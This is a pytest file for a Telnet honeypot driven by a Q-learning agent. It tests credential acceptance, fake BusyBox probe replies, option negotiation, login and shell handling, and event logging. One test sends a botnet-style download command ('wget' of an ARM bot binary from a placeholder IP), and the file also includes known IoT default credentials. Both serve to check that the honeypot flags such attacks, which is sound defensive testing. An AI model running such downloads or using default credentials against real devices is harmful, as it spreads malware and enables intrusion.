import asyncio

import pytest

from agent import ACTIONS
from conftest import load_app, of_type

telnet = load_app("telnet")
IAC, DO, WILL, SB, SE = 255, 253, 251, 250, 240


class FakeStateManager:
    def load_state(self):
        return None

    def save_state(self, state):
        return True


async def read_until(reader, token: bytes, timeout=5) -> bytes:
    buf = b""
    while token not in buf:
        chunk = await asyncio.wait_for(reader.read(4096), timeout)
        if not chunk:
            break
        buf += chunk
    return buf


@pytest.fixture
def honeypot():
    agent = telnet.QLearningAgent(state_manager=FakeStateManager(), epsilon=0.0, epsilon_min=0.0)
    return telnet.TelnetHoneypot(agent, seed_salt="test")


def test_credentials_policy():
    assert telnet.credentials_accepted("root", "xc3511", 1)
    assert not telnet.credentials_accepted("root", "S3cret!", 1)
    assert telnet.credentials_accepted("root", "S3cret!", 2)
    assert not telnet.credentials_accepted("root", "", 3)


def test_busybox_probe_answers():
    assert telnet.iot_response("/bin/busybox ECCHI") == "ECCHI: applet not found\n"
    assert telnet.iot_response("enable") == ""
    assert telnet.iot_response("busybox wget") is None
    assert telnet.iot_response("ls -la") is None


async def test_login_and_shell(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)

    greeting = await read_until(reader, b"login: ")
    assert bytes([IAC, WILL, 1]) in greeting  # server takes over echo

    # Client noise the server must swallow: option negotiation + subnegotiation.
    writer.write(bytes([IAC, DO, 1, IAC, SB, 31, 0, 80, 0, 24, IAC, SE]) + b"admin\r\n")
    await read_until(reader, b"Password: ")
    writer.write(b"nope\r\n")
    assert b"Login incorrect" in await read_until(reader, b"login: ")

    writer.write(b"root\r\n")
    await read_until(reader, b"Password: ")
    writer.write(b"hunter2\r\n")
    assert (await read_until(reader, b"# ")).rstrip().endswith(b"#")

    writer.write(b"/bin/busybox CRUX; id\r\n")
    out = await read_until(reader, b"uid=0(root)")
    assert b"CRUX: applet not found" in out
    writer.write(b"exit\r\n")
    await read_until(reader, b"logout")
    writer.close()
    await asyncio.sleep(0.1)

    logins = of_type(events, "login_failure") + of_type(events, "login_success")
    assert [(e["data"]["username"], e["data"]["password"], e["data"]["success"]) for e in logins] == [
        ("admin", "nope", False), ("root", "hunter2", True)]
    commands = [e["data"]["command"] for e in of_type(events, "command")]
    assert commands == ["/bin/busybox CRUX", "id", "exit"]
    assert all(e["data"]["rl_action"] in ACTIONS for e in of_type(events, "command"))
    assert of_type(events, "disconnection")[0]["data"]["commands"] == 3


async def test_malicious_command_is_flagged(events, serve, honeypot):
    port = await serve(honeypot.handle)
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    for line, prompt in ((b"root", b"Password: "), (b"xc3511", b"# ")):
        await read_until(reader, b"login: " if line == b"root" else b"Password: ")
        writer.write(line + b"\r\n")
    await read_until(reader, b"# ")
    writer.write(b"wget http://203.0.113.9/bot.arm7\r\n")
    await read_until(reader, b"# ")
    writer.close()
    await asyncio.sleep(0.1)
    cmd = of_type(events, "command")[0]["data"]
    assert cmd["rl_pattern"] == "download"
    assert cmd["is_malicious"] is True
